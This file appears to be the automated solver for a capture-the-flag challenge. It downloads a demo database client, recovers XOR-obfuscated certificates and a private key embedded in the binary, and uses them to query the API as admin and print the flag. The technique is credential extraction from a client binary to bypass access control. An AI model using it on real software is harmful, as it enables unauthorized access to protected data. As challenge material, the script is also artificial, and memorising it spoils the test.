#!/usr/bin/env python3

import json
import re
import stat
import subprocess
import sys
import tempfile
from pathlib import Path

import requests


FLAG_RE = re.compile(r"FLAG\{[^}]+\}")


def load_config() -> dict[str, str]:
    config_path = Path(sys.argv[1]) if len(sys.argv) > 1 else Path(__file__).with_name("config.json")
    return json.loads(config_path.read_text(encoding="utf-8"))


def derive_key(label: bytes, length: int) -> bytes:
    state = 0x9E3779B97F4A7C15
    for byte in label:
        state ^= byte
        state = ((state << 7) | (state >> 57)) & 0xFFFFFFFFFFFFFFFF
        state = (state * 0xBF58476D1CE4E5B9) & 0xFFFFFFFFFFFFFFFF
    key = bytearray()
    target = max(length, 32)
    while len(key) < target:
        state ^= state >> 30
        state = (state * 0xBF58476D1CE4E5B9) & 0xFFFFFFFFFFFFFFFF
        state ^= state >> 27
        state = (state * 0x94D049BB133111EB) & 0xFFFFFFFFFFFFFFFF
        state ^= state >> 31
        key.extend(state.to_bytes(8, "little"))
    return bytes(key[:target])


def xor_bytes(left: bytes, right: bytes) -> bytes:
    return bytes(a ^ b for a, b in zip(left, right))


def recover_pem(binary: bytes, label: str, marker: bytes, min_len: int, max_len: int) -> bytes:
    for length in range(min_len, max_len + 1):
        key = derive_key(label.encode("ascii"), length)
        cipher_prefix = xor_bytes(marker, key[:len(marker)])
        candidate = binary.find(cipher_prefix)
        while candidate != -1:
            plaintext = xor_bytes(binary[candidate:candidate + length], key)
            if plaintext.startswith(marker) and plaintext.rstrip().endswith(b"-----END CERTIFICATE-----"):
                return plaintext
            if plaintext.startswith(marker) and plaintext.rstrip().endswith(b"-----END PRIVATE KEY-----"):
                return plaintext
            candidate = binary.find(cipher_prefix, candidate + 1)
    raise AssertionError(f"unable to recover {label}")


def extract_material(binary_path: Path, output_dir: Path) -> tuple[tuple[str, str], str]:
    blob = binary_path.read_bytes()
    ca = recover_pem(blob, "ca.crt", b"-----BEGIN CERTIFICATE-----", 900, 2200)
    client_cert = recover_pem(blob, "client.crt", b"-----BEGIN CERTIFICATE-----", 900, 2200)
    client_key = recover_pem(blob, "client.key", b"-----BEGIN PRIVATE KEY-----", 1200, 2600)
    ca_path = output_dir / "ca.crt"
    cert_path = output_dir / "client.crt"
    key_path = output_dir / "client.key"
    ca_path.write_bytes(ca)
    cert_path.write_bytes(client_cert)
    key_path.write_bytes(client_key)
    return (str(cert_path), str(key_path)), str(ca_path)


def run_client(binary_path: Path, *args: str) -> subprocess.CompletedProcess[str]:
    return subprocess.run([str(binary_path), *args], capture_output=True, text=True, check=False, timeout=10)


def describe_result(result: subprocess.CompletedProcess[str]) -> str:
    stdout = result.stdout.strip()
    stderr = result.stderr.strip()
    return f"exit={result.returncode}, stdout={stdout!r}, stderr={stderr!r}"


def validate_binary(binary_path: Path, guest_user: str) -> None:
    help_result = run_client(binary_path, "--help")
    assert help_result.returncode == 0, f"dbclient help failed: {describe_result(help_result)}"
    help_text = help_result.stdout.lower()
    assert "demo client" in help_text, f"dbclient help did not mention demo client: {describe_result(help_result)}"
    assert "admin account is not allowed" in help_text, f"dbclient help did not explain the admin restriction: {describe_result(help_result)}"

    listed = run_client(binary_path, "list", guest_user)
    assert listed.returncode == 0, f"dbclient list failed: {describe_result(listed)}"
    assert re.search(r"^\d+\s+.+$", listed.stdout, re.MULTILINE), f"dbclient list did not return invoice rows: {describe_result(listed)}"

    blocked = run_client(binary_path, "read", "admin", "1")
    assert blocked.returncode != 0, f"dbclient unexpectedly allowed admin read: {describe_result(blocked)}"
    assert "permission denied" in blocked.stderr.lower(), f"dbclient denied read without the expected message: {describe_result(blocked)}"


def main() -> int:
    config = load_config()
    try:
        with tempfile.TemporaryDirectory() as tmp_dir:
            temp_dir = Path(tmp_dir)
            binary_path = temp_dir / "dbclient"

            response = requests.get(config["download_url"], timeout=10)
            response.raise_for_status()
            binary_path.write_bytes(response.content)
            binary_path.chmod(binary_path.stat().st_mode | stat.S_IXUSR)

            validate_binary(binary_path, config.get("user", "guest"))

            cert, verify = extract_material(binary_path, temp_dir)

            listed = requests.get(f"{config['api_url']}/invoices", params={"user": "admin"}, cert=cert, verify=verify, timeout=10)
            listed.raise_for_status()
            invoice_id = listed.json()[0]["id"]

            read = requests.get(f"{config['api_url']}/invoice", params={"user": "admin", "id": invoice_id}, cert=cert, verify=verify, timeout=10)
            read.raise_for_status()
            flag = FLAG_RE.search(read.json()["body"])
            assert flag is not None
            print(flag.group(0))
            return 0
    except (OSError, AssertionError, KeyError, IndexError, requests.RequestException, subprocess.SubprocessError) as exc:
        print(exc, file=sys.stderr)
        return 1


if __name__ == "__main__":
    raise SystemExit(main())
